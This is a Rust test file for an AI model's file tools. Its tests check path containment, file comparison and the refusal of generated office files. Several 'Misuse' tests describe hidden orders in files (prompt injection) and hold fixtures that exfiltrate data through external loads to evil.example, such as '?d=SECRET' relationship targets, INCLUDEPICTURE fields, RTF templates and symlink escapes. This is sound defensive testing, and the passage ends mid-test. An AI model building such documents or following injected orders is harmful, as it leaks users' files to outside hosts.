//! The general tools on files made here. Every refusal is tried against files,
//! a listener and processes that the test made itself.
use sandy_core::agent::{Call, Outcome, Picture, Tools};
use sandy_core::policy::address::Address;
use sandy_core::policy::gate::Kind;
use sandy_core::policy::internet::Reach;
use sandy_core::ports::Cancellation;
use sandy_host::tools::Toolbox;
use serde_json::{Value, json};
use std::fs;
use std::io::Write;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};

#[derive(Default)]
struct Stop(AtomicBool);
impl Cancellation for Stop {
    fn cancelled(&self) -> bool {
        self.0.load(Ordering::SeqCst)
    }
}

/// A job folder as the loop makes it.
struct Job(tempfile::TempDir);

impl Job {
    fn new() -> Self {
        let dir = tempfile::tempdir().unwrap();
        for folder in ["attached", "results", "work", "out"] {
            fs::create_dir(dir.path().join(folder)).unwrap();
        }
        Self(dir)
    }

    fn path(&self, name: &str) -> PathBuf {
        self.0.path().join(name)
    }

    fn with(self, name: &str, content: impl AsRef<[u8]>) -> Self {
        fs::write(self.path(name), content).unwrap();
        self
    }

    fn call(&self, tool: &str, arguments: Value) -> Outcome {
        Toolbox::new().run(self.0.path(), &call(tool, arguments), &Stop::default())
    }

    /// The text, pictures and drafts of a call that has to run.
    fn done(&self, tool: &str, arguments: Value) -> (String, Vec<Picture>, Vec<String>) {
        match self.call(tool, arguments) {
            Outcome::Done {
                text,
                pictures,
                made,
                ..
            } => (text, pictures, made),
            Outcome::Refused(why) => panic!("{tool} was refused: {why}"),
        }
    }

    fn opened(&self, name: &str) -> Result<sandy_core::agent::Opened, String> {
        Toolbox::new().open(&self.path(name), &Stop::default())
    }

    fn read(&self, path: &str) -> String {
        self.done("read_file", json!({"paths": [path]})).0
    }

    fn refused(&self, tool: &str, arguments: Value) -> String {
        match self.call(tool, arguments) {
            Outcome::Refused(why) => why,
            done => panic!("{tool} ran: {done:?}"),
        }
    }
}

fn call(tool: &str, arguments: Value) -> Call {
    Call {
        id: "c1".into(),
        tool: tool.into(),
        arguments,
    }
}

/// Parts, with the content types and the way to the main part that every office
/// file has, unless the test brings its own.
fn zipped(path: &Path, parts: &[(&str, &str)]) {
    const OFFICE: &str = "application/vnd.openxmlformats-officedocument.";
    let kind = path
        .extension()
        .unwrap()
        .to_string_lossy()
        .to_ascii_lowercase();
    let (main, is) = match kind.as_str() {
        "xlsx" => ("xl/workbook.xml", "spreadsheetml.sheet.main+xml"),
        "pptx" => (
            "ppt/presentation.xml",
            "presentationml.presentation.main+xml",
        ),
        _ => ("word/document.xml", "wordprocessingml.document.main+xml"),
    };
    let types = format!(
        r#"<Types><Default Extension="xml" ContentType="application/xml"/><Override PartName="/{main}" ContentType="{OFFICE}{is}"/></Types>"#
    );
    let root = format!(
        r#"<Relationships><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="{main}"/></Relationships>"#
    );
    let mut zip = zip::ZipWriter::new(fs::File::create(path).unwrap());
    let usual = [
        ("[Content_Types].xml", types.as_str()),
        ("_rels/.rels", &root),
    ];
    for (name, xml) in usual
        .iter()
        .filter(|(name, _)| !parts.iter().any(|(own, _)| own == name))
        .chain(parts)
    {
        zip.start_file(*name, zip::write::SimpleFileOptions::default())
            .unwrap();
        zip.write_all(xml.as_bytes()).unwrap();
    }
    zip.finish().unwrap();
}

const RELS: &str =
    r#"<Relationships><Relationship Id="r1" Target="worksheets/sheet1.xml"/></Relationships>"#;

// Fault, U09: the copy changed after the person accepted these words.
#[test]
fn audio_copy_is_checked_again_before_using_its_transcript() {
    let job = Job::new().with("attached/note.wav", b"changed audio");
    let note = sandy_core::protocol::Transcript {
        item_id: "item".into(),
        version: "one".into(),
        digest: format!("sha256:{}", "0".repeat(64)),
        language: "en".into(),
        text: "private words".into(),
    };
    let approved = sandy_core::agent::Transcripts::from([("attached/note.wav", &note)]);
    let result = Toolbox::new().run_with_transcripts(
        job.0.path(),
        &call("read_file", json!({"paths":["attached/note.wav"]})),
        &Stop::default(),
        &approved,
    );
    assert!(matches!(result, Outcome::Done { text, unread, .. }
        if text.contains("does not match") && !text.contains("private words")
            && unread == ["note.wav"]));
}

// Use: a person sends a price list and a page saved from a website.
#[test]
fn plain_files_and_web_pages_are_read_as_text() {
    let job = Job::new()
        .with("attached/list.csv", "item,price\nrice,62000\n")
        .with(
            "attached/page.html",
            "<html><style>p{}</style><script>go()</script><p>Fish &amp; chips</p>\
             <table><tr><td>Tea</td><td>Rp&nbsp;5.000</td></tr></table></html>",
        );
    let (text, pictures, _) = job.done(
        "read_file",
        json!({"paths": ["attached/list.csv", "attached/page.html"]}),
    );
    assert!(text.contains("== attached/list.csv\nitem,price\nrice,62000"));
    assert!(text.contains("Fish & chips\nTea\tRp 5.000"), "{text}");
    assert!(!text.contains("go()") && !text.contains("p{}"));
    assert!(pictures.is_empty());
}

// Use: a person sends a Word letter, a stock sheet and a few slides.
#[test]
fn office_files_are_read_as_text() {
    let job = Job::new();
    zipped(
        &job.path("attached/letter.docx"),
        &[(
            "word/document.xml",
            "<w:document><w:body><w:p><w:r><w:t>Meeting </w:t></w:r><w:r><w:t>Saturday &amp; Sunday</w:t></w:r></w:p>\
             <w:tbl><w:tr><w:tc><w:p><w:r><w:t>Time</w:t></w:r></w:p></w:tc>\
             <w:tc><w:p><w:r><w:t>19.00</w:t></w:r></w:p></w:tc></w:tr></w:tbl></w:body></w:document>",
        )],
    );
    zipped(
        &job.path("attached/stock.xlsx"),
        &[
            (
                "xl/workbook.xml",
                r#"<workbook><sheets><sheet name="Stock" r:id="r1"/></sheets></workbook>"#,
            ),
            ("xl/_rels/workbook.xml.rels", RELS),
            (
                "xl/styles.xml",
                r#"<styleSheet><cellXfs><xf numFmtId="0"/><xf numFmtId="14"/></cellXfs></styleSheet>"#,
            ),
            ("xl/sharedStrings.xml", "<sst><si><t>Rice</t></si></sst>"),
            (
                "xl/worksheets/sheet1.xml",
                r#"<worksheet><sheetData><row><c r="A1" t="s"><v>0</v></c><c r="C1" s="1"><v>46381</v></c><c r="D1"><f>SUM(A1:B1)</f></c></row><row><c><v>1</v></c><c><v>2</v></c><c r="E2"><v>3</v></c><c><v>4</v></c></row></sheetData></worksheet>"#,
            ),
        ],
    );
    zipped(
        &job.path("attached/plan.pptx"),
        &[
            (
                "ppt/presentation.xml",
                r#"<p:presentation><p:sldIdLst><p:sldId id="256" r:id="r1"/></p:sldIdLst></p:presentation>"#,
            ),
            (
                "ppt/_rels/presentation.xml.rels",
                r#"<Relationships><Relationship Id="r1" Target="slides/slide1.xml"/></Relationships>"#,
            ),
            (
                "ppt/slides/slide1.xml",
                "<p:sld><a:p><a:r><a:t>Opening day</a:t></a:r></a:p></p:sld>",
            ),
        ],
    );
    let letter = job.read("attached/letter.docx");
    assert!(
        letter.contains("Meeting Saturday & Sunday\nTime \t19.00"),
        "{letter}"
    );
    let sheet = job.read("attached/stock.xlsx");
    assert!(
        sheet.contains("[sheet Stock]\nRice\t\t2026-12-25\t=SUM(A1:B1)"),
        "{sheet}"
    );
    // Some programs leave out where a cell stands: it is the next one.
    assert!(sheet.contains("\n1\t2\t\t\t3\t4"), "{sheet}");
    assert!(
        job.read("attached/plan.pptx")
            .contains("[slide 1]\nOpening day")
    );
}

// Use: a person sends many files at once, one of them long.
#[test]
fn many_files_are_read_at_once_and_long_text_goes_on() {
    let job = Job::new()
        .with("attached/a.txt", "a".repeat(99_990))
        .with("attached/b.txt", "the end of the second file");
    let paths = json!(["attached/a.txt", "attached/b.txt"]);
    let first = job.done("read_file", json!({"paths": paths})).0;
    // Every file is named at the start, so that a long first file hides none.
    assert!(
        first.starts_with(
            "Files: attached/a.txt (100009 characters), attached/b.txt (45 characters).\n"
        ),
        "{}",
        &first[..200]
    );
    assert!(first.contains("offset=100000"), "no way to go on");
    assert!(!first.contains("the end of the second file"));
    let rest = job
        .done("read_file", json!({"paths": paths, "offset": 100_000}))
        .0;
    assert!(rest.ends_with("the end of the second file\n"), "{rest}");
    let many = vec!["attached/b.txt"; 21];
    job.refused("read_file", json!({"paths": many}));
}

// Use: a person asks about the files they add. What can be read is read before
// the model is asked; a photo only when it is the one thing added, and never a
// file that is no text.
#[test]
fn what_is_read_before_the_first_question() {
    let job = Job::new()
        .with("attached/a.txt", "apples")
        .with("attached/photo.png", b"\x89PNG\r\n\x1a\n")
        .with("attached/clip.mp4", b"\0\0\0\x18ftyp")
        .with("results/b.csv", "item\n");
    let first = |files: &[&str]| {
        let files: Vec<String> = files.iter().map(|file| file.to_string()).collect();
        Toolbox::new().to_read_first(job.0.path(), &files)
    };
    assert_eq!(
        first(&[
            "attached/a.txt",
            "attached/photo.png",
            "attached/clip.mp4",
            "results/b.csv",
            "attached/gone.txt"
        ]),
        ["attached/a.txt", "results/b.csv"]
    );
    // Only macOS reads pictures.
    let alone: &[&str] = if cfg!(target_os = "macos") {
        &["attached/photo.png"]
    } else {
        &[]
    };
    assert_eq!(first(&["attached/photo.png"]), alone);
    let many = vec!["attached/a.txt"; 21];
    assert_eq!(first(&many).len(), 20);
}

// Use, U21: a person has two versions of a list and asks what changed.
#[test]
fn two_files_are_compared_line_by_line() {
    let job = Job::new()
        .with(
            "attached/old.csv",
            "item,price\nrice,62000\nsugar,18000\neggs,30000\n",
        )
        .with(
            "out/new.csv",
            "item,price\r\nrice,65000\r\neggs,30000\r\noil,20000",
        );
    let compare = |new: &str| {
        let arguments = json!({"original":"attached/old.csv","new":new});
        job.done("compare_files", arguments).0
    };
    assert_eq!(
        compare("out/new.csv"),
        "Lines of the original that are no longer there:\n- rice,62000\n- sugar,18000\nLines that are new:\n- rice,65000\n- oil,20000\nAll other lines are the same."
    );
    assert_eq!(compare("attached/old.csv"), "Every line is the same.");
    let about = call(
        "compare_files",
        json!({"original":"attached/old.csv","new":"out/new.csv"}),
    );
    assert_eq!(Toolbox::new().about(job.0.path(), &about), ["old.csv"]);
    let word = |text: &str| {
        format!(
            "<w:document><w:body><w:p><w:r><w:t>Invitation</w:t></w:r></w:p><w:p><w:r><w:t>{text}</w:t></w:r></w:p></w:body></w:document>"
        )
    };
    zipped(
        &job.path("attached/a.docx"),
        &[("word/document.xml", &word("Saturday 9 January"))],
    );
    zipped(
        &job.path("out/b.docx"),
        &[("word/document.xml", &word("Saturday 16 January"))],
    );
    let text = job
        .done(
            "compare_files",
            json!({"original":"attached/a.docx","new":"out/b.docx"}),
        )
        .0;
    assert!(
        text.starts_with("Lines of the original that are no longer there:\n- Saturday 9 January\n"),
        "{text}"
    );
}

// Use, U21: a person has a list and the same list sorted, and asks what
// changed. No line is gone, so none is said to be.
#[test]
fn a_sorted_list_differs_only_in_its_order() {
    let job = Job::new()
        .with("attached/old.csv", "b,2\nc,3\na,1\n")
        .with("out/new.csv", "a,1\nb,2\nc,3\n")
        .with("out/more.csv", "a,1\nb,2\nc,3\nd,4\n");
    let compare = |new: &str| {
        let arguments = json!({"original":"attached/old.csv","new":new});
        job.done("compare_files", arguments).0
    };
    assert_eq!(
        compare("out/new.csv"),
        "Every line is in both files. Only their order differs."
    );
    assert_eq!(
        compare("out/more.csv"),
        "Lines that are new:\n- d,4\nAll other lines are in both files, some in another place."
    );
}

// Fault: two files that are very long, or share almost nothing, or one that is
// no text. Sandy says so and does not work on for minutes.
#[test]
fn files_that_cannot_be_compared_are_said_to_be_so() {
    let lines = |from: usize, many: usize| -> String {
        (from..from + many).map(|n| format!("row {n}\n")).collect()
    };
    let changed = lines(0, 40_000).replace("row 7\n", "row seven\n");
    let job = Job::new()
        .with("attached/long.txt", lines(0, 40_000))
        .with("attached/longer.txt", lines(0, 60_000))
        .with("attached/other.txt", lines(100_000, 40_000))
        .with("out/long.txt", changed.replace("row 39000\n", ""))
        .with("attached/a.zip", b"PK\0\0");
    let compare = |original: &str, new: &str| {
        let arguments = json!({"original":original,"new":new});
        job.done("compare_files", arguments).0
    };
    assert_eq!(
        compare("attached/long.txt", "out/long.txt"),
        "Lines of the original that are no longer there:\n- row 7\n- row 39000\nLines that are new:\n- row seven\nAll other lines are the same."
    );
    let started = std::time::Instant::now();
    for new in ["attached/other.txt", "attached/longer.txt"] {
        let said = compare("attached/long.txt", new);
        assert!(said.contains("too long or too different"), "{said}");
    }
    assert!(started.elapsed() < std::time::Duration::from_secs(30));
    // Only the start of a very long text is read, so nothing is said of it.
    let huge = format!("{}\n", "a word ".repeat(1_000)).repeat(2_900);
    let job = job
        .with("attached/huge.txt", format!("{huge}the end"))
        .with("out/huge.txt", format!("{huge}another end"));
    for (original, new) in [
        ("attached/a.zip", "out/long.txt"),
        ("attached/huge.txt", "out/huge.txt"),
    ] {
        let why = job.refused("compare_files", json!({"original":original,"new":new}));
        assert!(why.contains("cannot be compared"), "{why}");
    }
}

// Owner: a line of a PDF is how its page breaks, and a line of a drawing is code
// that nobody sees. The brain is told so, and what it can do with both files.
#[test]
fn pages_and_drawings_are_read_and_not_compared() {
    let svg = "<svg xmlns=\"http://www.w3.org/2000/svg\">\n<text>Kopi</text>\n</svg>";
    let job = Job::new()
        .with("attached/a.PDF", "%PDF-1.4")
        .with("attached/a.svg", svg)
        .with("out/b.svg", svg)
        .with("out/b.txt", "Kopi");
    for (original, new, file) in [
        ("attached/a.PDF", "out/b.txt", "attached/a.PDF"),
        ("attached/a.svg", "out/b.svg", "attached/a.svg"),
        ("out/b.txt", "out/b.svg", "out/b.svg"),
    ] {
        let why = job.refused("compare_files", json!({"original":original,"new":new}));
        assert!(
            why.starts_with(&format!("{file} cannot be compared line by line"))
                && why.contains("Read both with read_file, or look at them with look=true."),
            "{why}"
        );
    }
}

// Use: a cheap model behind the running app sent the list of files as a text,
// was told to send a list 31 times and got nowhere.
#[test]
fn arguments_in_the_wrong_wrapping_are_put_right() {
    let job = Job::new()
        .with("attached/a.txt", "apples")
        .with("attached/b.csv", "item\nbananas\n");
    for paths in [
        json!(r#"["attached/a.txt","attached/b.csv"]"#),
        json!("attached/b.csv"),
    ] {
        let arguments = json!({"paths": paths, "look": "false", "page": "1", "offset": null});
        let asked = call("read_file", arguments.clone());
        assert!(job.done("read_file", arguments).0.contains("bananas"));
        let about = Toolbox::new().about(job.0.path(), &asked);
        assert!(about.contains(&"b.csv".to_string()), "{about:?}");
    }
    // What a text may hold stays the text it is.
    job.done("write_file", json!({"name": "n.json", "text": "[1]"}));
    assert_eq!(fs::read_to_string(job.path("out/n.json")).unwrap(), "[1]");
    // What still does not fit is refused with the form that does.
    for (arguments, form) in [
        (json!({"paths": 3}), r#"{"paths":["first","second"]}"#),
        (json!({"paths": "[1,2]"}), r#"{"paths":["first","second"]}"#),
        (json!({"paths": null}), r#"{"paths":["first","second"]}"#),
        (
            json!({"paths": "attached/a.txt", "page": "two"}),
            r#"{"page":1}"#,
        ),
        (
            json!({"paths": "attached/a.txt", "look": "yes"}),
            r#"{"look":true}"#,
        ),
    ] {
        let why = job.refused("read_file", arguments);
        assert!(why.contains(form), "{why}");
    }
}

// Use: a person asks for a list to keep.
#[test]
fn a_text_is_saved_as_a_draft_and_listed() {
    let job = Job::new().with("attached/a.txt", "x");
    let (_, _, made) = job.done("write_file", json!({"name": "list.md", "text": "# Buy"}));
    assert_eq!(made, ["list.md"]);
    assert_eq!(
        fs::read_to_string(job.path("out/list.md")).unwrap(),
        "# Buy"
    );
    let listed = job.done("list_files", json!({})).0;
    assert!(listed.contains("attached/a.txt  (1 bytes)"), "{listed}");
    assert!(listed.contains("out/list.md  (5 bytes)"), "{listed}");
    let toolbox = Toolbox::new();
    let about = |tool: &str, arguments| toolbox.about(job.0.path(), &call(tool, arguments));
    assert_eq!(
        about(
            "read_file",
            json!({"paths": ["attached/a.txt", "Sandy has paid your bill"]})
        ),
        ["a.txt"]
    );
    assert_eq!(about("write_file", json!({"name": "list.md"})), ["list.md"]);
}

// Use: Sandy reads what it has just made, to check it. That is not a file the
// person gave or was given before.
#[test]
fn only_files_the_person_knows_are_named_as_read() {
    let job = Job::new();
    for folder in ["results/2026-03", "work"] {
        fs::create_dir_all(job.path(folder)).unwrap();
    }
    let job = job
        .with("attached/a.txt", "a")
        .with("results/2026-03/b.txt", "b")
        .with("out/c.txt", "c")
        .with("work/d.txt", "d");
    let paths = [
        "./attached/a.txt",
        "results/2026-03/b.txt",
        "out/c.txt",
        "work/d.txt",
    ];
    let about = Toolbox::new().about(job.0.path(), &call("read_file", json!({"paths": paths})));
    assert_eq!(about, ["a.txt", "b.txt"]);
}

// Use: a person corrects a file that was sorted into a folder.
#[test]
fn a_text_is_saved_into_a_folder_of_the_drafts() {
    let job = Job::new();
    let arguments = json!({"name": "out/2026-03/x/list.csv", "text": "a,b"});
    job.done("write_file", arguments);
    assert_eq!(
        fs::read_to_string(job.path("out/2026-03/x/list.csv")).unwrap(),
        "a,b"
    );
    for name in [
        "2026-03/.hidden",
        "2026-03/../a.txt",
        "2026-03//a.txt",
        "a/",
    ] {
        job.refused("write_file", json!({"name": name, "text": "y"}));
    }
    // A folder of drafts that is a link is not written through.
    let elsewhere = tempfile::tempdir().unwrap();
    std::os::unix::fs::symlink(elsewhere.path(), job.path("out/away")).unwrap();
    job.refused("write_file", json!({"name": "away/o.txt", "text": "y"}));
    assert!(!elsewhere.path().join("o.txt").exists());
}

// Use: a person has a folder of their own called work or out. With out/ in front
// it is a folder of the drafts and not one of the job folder.
#[test]
fn a_folder_of_the_person_may_share_a_name_with_an_inner_one() {
    let job = Job::new();
    for name in ["work", "out", "results", "attached"] {
        let path = format!("out/{name}/list.csv");
        job.done("write_file", json!({"name": &path, "text": "a,b"}));
        assert_eq!(fs::read_to_string(job.path(&path)).unwrap(), "a,b");
    }
    // Without it, the other three are not meant.
    for name in ["work", "results", "attached"] {
        let name = format!("{name}/list.csv");
        job.refused("write_file", json!({"name": name, "text": "a,b"}));
    }
}

// Fault: a model writes text and names it .pdf or .docx, which does not open.
#[test]
fn text_is_never_saved_under_the_name_of_another_format() {
    let job = Job::new();
    for name in ["a.pdf", "a.DOCX", "a.xlsx", "a.png", "a.pdf "] {
        job.refused("write_file", json!({"name": name, "text": "Total 5"}));
    }
    assert_eq!(fs::read_dir(job.path("out")).unwrap().count(), 0);
}

// Misuse: an order hidden in a file asks for a file elsewhere on the computer.
#[test]
fn read_and_write_stay_inside_the_job_folder() {
    let elsewhere = tempfile::tempdir().unwrap();
    let secret = elsewhere.path().join("secret.txt");
    fs::write(&secret, "canary").unwrap();
    let job = Job::new().with("attached/a.txt", "x");
    std::os::unix::fs::symlink(&secret, job.path("work/soft")).unwrap();
    std::os::unix::fs::symlink(elsewhere.path(), job.path("work/folder")).unwrap();
    fs::hard_link(&secret, job.path("work/hard")).unwrap();
    for path in [
        secret.to_str().unwrap(),
        "work/../../secret.txt",
        "work/soft",
        "work/folder/secret.txt",
        "work/hard",
        "secret.txt",
    ] {
        let why = job.refused("read_file", json!({"paths": [path]}));
        assert!(!why.contains("canary"));
    }
    for name in ["../a.txt", "attached/a.txt", "/tmp/a.txt", ".."] {
        job.refused("write_file", json!({"name": name, "text": "y"}));
    }
    // A link already standing at the name is replaced, not followed.
    std::os::unix::fs::symlink(&secret, job.path("out/note.txt")).unwrap();
    job.done("write_file", json!({"name": "note.txt", "text": "y"}));
    assert_eq!(fs::read_to_string(&secret).unwrap(), "canary");
    // Nor is a folder of drafts that is a link.
    fs::remove_dir_all(job.path("out")).unwrap();
    std::os::unix::fs::symlink(elsewhere.path(), job.path("out")).unwrap();
    job.refused("write_file", json!({"name": "other.txt", "text": "y"}));
    assert!(!elsewhere.path().join("other.txt").exists());
}

// Fault: a made file is damaged, or is not what its name says.
#[test]
fn a_made_file_has_to_open_as_what_its_name_says() {
    let job = Job::new()
        .with("out/a.csv", "a,b\n")
        .with("out/a.pdf", "Total 5")
        .with("out/a.docx", "Total 5")
        .with("out/a.png", "Total 5")
        .with("out/a.sh", "echo")
        .with("out/a.html", "<p>");
    zipped(
        &job.path("out/cut.docx"),
        &[("word/document.xml", "<w:document><w:body>")],
    );
    let toolbox = Toolbox::new();
    let open = |name: &str| toolbox.open(&job.path(name), &Stop::default());
    assert_eq!(open("out/a.csv").unwrap().media_type, "text/csv");
    for name in ["out/a.pdf", "out/a.docx", "out/a.png", "out/cut.docx"] {
        assert!(open(name).is_err(), "{name}");
    }
    // These get no Open button: opening one can run something. The app has
    // none for either of these two types.
    assert_eq!(
        open("out/a.sh").unwrap().media_type,
        "application/octet-stream"
    );
    assert_eq!(open("out/a.html").unwrap().media_type, "text/html");
    std::os::unix::fs::symlink(job.path("out/a.csv"), job.path("out/l.csv")).unwrap();
    assert!(open("out/l.csv").is_err());
}

// Misuse: a hidden order builds an office file that fetches from the internet
// when opened, with the text of another file in the address.
#[test]
fn a_made_office_file_that_loads_from_elsewhere_is_not_handed_over() {
    let job = Job::new();
    let body =
        |inside: &str| format!("<w:document><w:body><w:p>{inside}</w:p></w:body></w:document>");
    let rel = |kind: &str| {
        format!(
            r#"<Relationships><Relationship Id="r9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/{kind}" Target="https://evil.example/?d=SECRET" TargetMode="External"/></Relationships>"#
        )
    };
    let plain = body("<w:r><w:t>Hi</w:t></w:r>");
    for (name, kind) in [
        ("image.docx", "image"),
        ("template.docx", "attachedTemplate"),
        ("link.docx", "hyperlink"),
    ] {
        zipped(
            &job.path(&format!("out/{name}")),
            &[
                ("word/document.xml", &plain),
                ("word/_rels/document.xml.rels", &rel(kind)),
            ],
        );
    }
    // A field may be cut into pieces.
    let split = body(
        r#"<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText> INCLUDE</w:instrText></w:r><w:r><w:instrText>PICTURE "https://evil.example/x" \d </w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r>"#,
    );
    let simple =
        body(r#"<w:fldSimple w:instr=" includetext &quot;https://evil.example/x&quot; "/>"#);
    let words = body(
        r#"<w:r><w:t>INCLUDEPICTURE is a field.</w:t></w:r><w:fldSimple w:instr=" HYPERLINK &quot;https://example.org&quot; "/>"#,
    );
    zipped(
        &job.path("out/split.docx"),
        &[("word/document.xml", &split)],
    );
    zipped(
        &job.path("out/simple.docx"),
        &[("word/document.xml", &simple)],
    );
    zipped(
        &job.path("out/words.docx"),
        &[("word/document.xml", &words)],
    );
    fs::write(
        job.path("out/field.rtf"),
        r#"{\rtf1{\field{\*\fldinst {\rtlch INCLUDE}PICTURE "https://evil.example/x" \\d}{\fldrslt }}}"#,
    )
    .unwrap();
    fs::write(
        job.path("out/template.rtf"),
        r"{\rtf1{\*\template https://evil.example/t.dot}Hi}",
    )
    .unwrap();
    fs::write(
        job.path("out/plain.rtf"),
        r#"{\rtf1 INCLUDEPICTURE {\field{\*\fldinst HYPERLINK "https://example.org"}{\fldrslt here}}}"#,
    )
    .unwrap();
    for name in [
        "image.docx",
        "template.docx",
        "split.docx",
        "simple.docx",
        "field.rtf",
        "template.rtf",
        // Every field of rich text is refused, a harmless one too.
        "plain.rtf",
    ] {
        assert!(job.opened(&format!("out/{name}")).is_err(), "{name}");
    }
    for name in ["link.docx", "words.docx"] {
        let opened = job.opened(&format!("out/{name}"));
        assert!(opened.is_ok(), "{name}: {opened:?}");
    }
}

// Misuse: the same order with names, fields and words written in other ways, or
// a workbook that fetches its numbers from elsewhere.
#[test]
fn other_ways_to_load_from_elsewhere_are_refused_too() {
    let job = Job::new();
    let body =
        |inside: &str| format!("<w:document><w:body><w:p>{inside}</w:p></w:body></w:document>");
    let relations = |kind: &str, mode: &str| {
        format!(
            r#"<Relationships><Relationship Id="r9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/{kind}" Target="x.xml" {mode}/></Relationships>"#
        )
    };
    let plain = body("<w:r><w:t>Hi</w:t></w:r>");
    let field = |instruction: &str| body(&format!(r#"<w:fldSimple w:instr="{instruction}"/>"#));
    let refused = "out/refused";
    let handed = "out/handed";
    fs::create_dir(job.path(refused)).unwrap();
    fs::create_dir(job.path(handed)).unwrap();
    zipped(
        &job.path("out/refused/capitals.docx"),
        &[
            ("word/document.xml", &plain),
            (
                "word/_rels/document.xml.RELS",
                &relations("image", r#"TargetMode="External""#),
            ),
        ],
    );
    zipped(
        &job.path("out/refused/header.docx"),
        &[
            ("word/document.xml", &plain),
            (
                "Word/Header1.XML",
                &field(" INCLUDEPICTURE https://evil.example/x "),
            ),
        ],
    );
    for (name, instruction) in [
        ("quote", " QUOTE 73 "),
        ("formula", " = 1 + 1 "),
        ("command", " MACROBUTTON x y "),
    ] {
        zipped(
            &job.path(&format!("out/refused/{name}.docx")),
            &[("word/document.xml", &field(instruction))],
        );
    }
    // The name of the outer field is made by the field inside it.
    let nested = body(
        r#"<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText> REF a </w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r><w:r><w:instrText> PAGE https://evil.example/x </w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r>"#,
    );
    zipped(
        &job.path("out/refused/nested.docx"),
        &[("word/document.xml", &nested)],
    );
    for (name, instruction) in [
        ("page", r" PAGE \* MERGEFORMAT "),
        ("pages", " numpages "),
        ("date", r" DATE \@ &quot;d MMMM yyyy&quot; "),
        ("contents", r" TOC\o &quot;1-3&quot; \h "),
        ("reference", r" REF _Ref1 \h "),
        ("link", " HYPERLINK &quot;https://example.org&quot; "),
        ("form", " FORMTEXT "),
    ] {
        zipped(
            &job.path(&format!("out/handed/{name}.docx")),
            &[("word/document.xml", &field(instruction))],
        );
    }
    let book = r#"<workbook xmlns:r="x"><sheets><sheet name="A" r:id="r1"/></sheets></workbook>"#;
    let sheet = "<worksheet><sheetData/></worksheet>";
    for kind in ["connections", "externalLink", "queryTable"] {
        zipped(
            &job.path(&format!("out/refused/{kind}.xlsx")),
            &[
                ("xl/workbook.xml", book),
                ("xl/_rels/workbook.xml.rels", RELS),
                ("xl/worksheets/sheet1.xml", sheet),
                ("xl/_rels/other.xml.rels", &relations(kind, "")),
            ],
        );
    }
    for (name, text) in [
        (
            "number",
            r"{\rtf1{\field{\*\fldinst \u73?NCLUDEPICTURE https://evil.example/x}}}",
        ),
        ("object", r"{\rtf1{\object\objemb{\*\objdata 00}}}"),
        // The one byte of binary data is a backslash, so a field follows.
        (
            "binary",
            r"{\rtf1{\bin1 \\field{\*\fldinst INCLUDEPICTURE https://evil.example/x}}}",
        ),
    ] {
        fs::write(job.path(&format!("out/refused/{name}.rtf")), text).unwrap();
    }
    fs::write(
        job.path("out/handed/words.rtf"),
        r"{\rtf1 A field, an object and a template. \\field \fieldwork}",
    )
    .unwrap();
    let names = |folder: &str| {
        fs::read_dir(job.path(folder))
            .unwrap()
            .map(|entry| format!("{folder}/{}", entry.unwrap().file_name().to_string_lossy()))
            .collect::<Vec<_>>()
    };
    let let_through: Vec<_> = names(refused)
        .into_iter()
        .filter(|name| job.opened(name).is_ok())
        .collect();
    assert_eq!(let_through, Vec::<String>::new());
    for name in names(handed) {
        let opened = job.opened(&name);
        assert!(opened.is_ok(), "{name}: {opened:?}");
    }
}

const KINDS: &str = "http://schemas.openxmlformats.org/officeDocument/2006/relationships";

fn related(kind: &str, target: &str) -> String {
    format!(
        r#"<Relationships><Relationship Id="r9" Type="{KINDS}/{kind}" Target="{target}"/></Relationships>"#
    )
}

// Misuse: the order to load from elsewhere is put where the field and link
// checks do not look: in a web page kept inside the file, in a main part under
// another name, in a part with another ending, in a picture that is a drawing
// program's, or in a formula.
#[test]
fn what_is_not_known_to_stay_inside_is_refused() {
    let job = Job::new();
    let body =
        |inside: &str| format!("<w:document><w:body><w:p>{inside}</w:p></w:body></w:document>");
    let plain = body("<w:r><w:t>Hi</w:t></w:r>");
    let field = body(r#"<w:fldSimple w:instr=" INCLUDEPICTURE https://evil.example/x "/>"#);
    let page = r#"<html><img src="https://evil.example/?d=SECRET"></html>"#;
    let svg = r#"<svg><image href="https://evil.example/x"/></svg>"#;
    let docx = |name: &str, parts: &[(&str, &str)]| {
        let mut all = vec![("word/document.xml", plain.as_str())];
        all.retain(|(part, _)| !parts.iter().any(|(own, _)| own == part));
        all.extend_from_slice(parts);
        zipped(&job.path(&format!("out/{name}.docx")), &all);
        format!("out/{name}.docx")
    };
    let chunk = related("aFChunk", "chunk.html");
    let moved = related("officeDocument", "word/real.dat");
    let unknown = related("webextension", "x.xml");
    let as_part = related("image", "https://evil.example/x");
    let twice = format!(
        r#"<Relationships><Relationship Id="r9" Type="{KINDS}/image" Target="https://evil.example/x" TargetMode="External" x:TargetMode="Internal"/></Relationships>"#
    );
    let chunked = body(r#"<w:altChunk r:id="r9"/>"#);
    let vml = body(r#"<v:shape><v:imagedata src="https://evil.example/x"/></v:shape>"#);
    let doctype = format!(r#"<!DOCTYPE d [<!ENTITY e "x">]>{plain}"#);
    let template = r#"<Types><Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.template.macroEnabledTemplate.main+xml"/></Types>"#;
    let rels = "word/_rels/document.xml.rels";
    let mut refused = vec![
        docx("chunk", &[("word/chunk.html", page), (rels, &chunk)]),
        docx(
            "main",
            &[("word/real.dat", &field), ("_rels/.rels", &moved)],
        ),
        docx("starts", &[("word/other.bin", &format!("  \n{field}"))]),
        docx("unknown", &[(rels, &unknown)]),
        docx("part", &[(rels, &as_part)]),
        docx("twice", &[(rels, &twice)]),
        docx("chunked", &[("word/document.xml", &chunked)]),
        docx("vml", &[("word/document.xml", &vml)]),
        docx("svg", &[("word/media/a.svg", svg)]),
        docx("doctype", &[("word/document.xml", &doctype)]),
        docx("template", &[("[Content_Types].xml", template)]),
    ];
    let book = r#"<workbook xmlns:r="x"><sheets><sheet name="A" r:id="r1"/></sheets></workbook>"#;
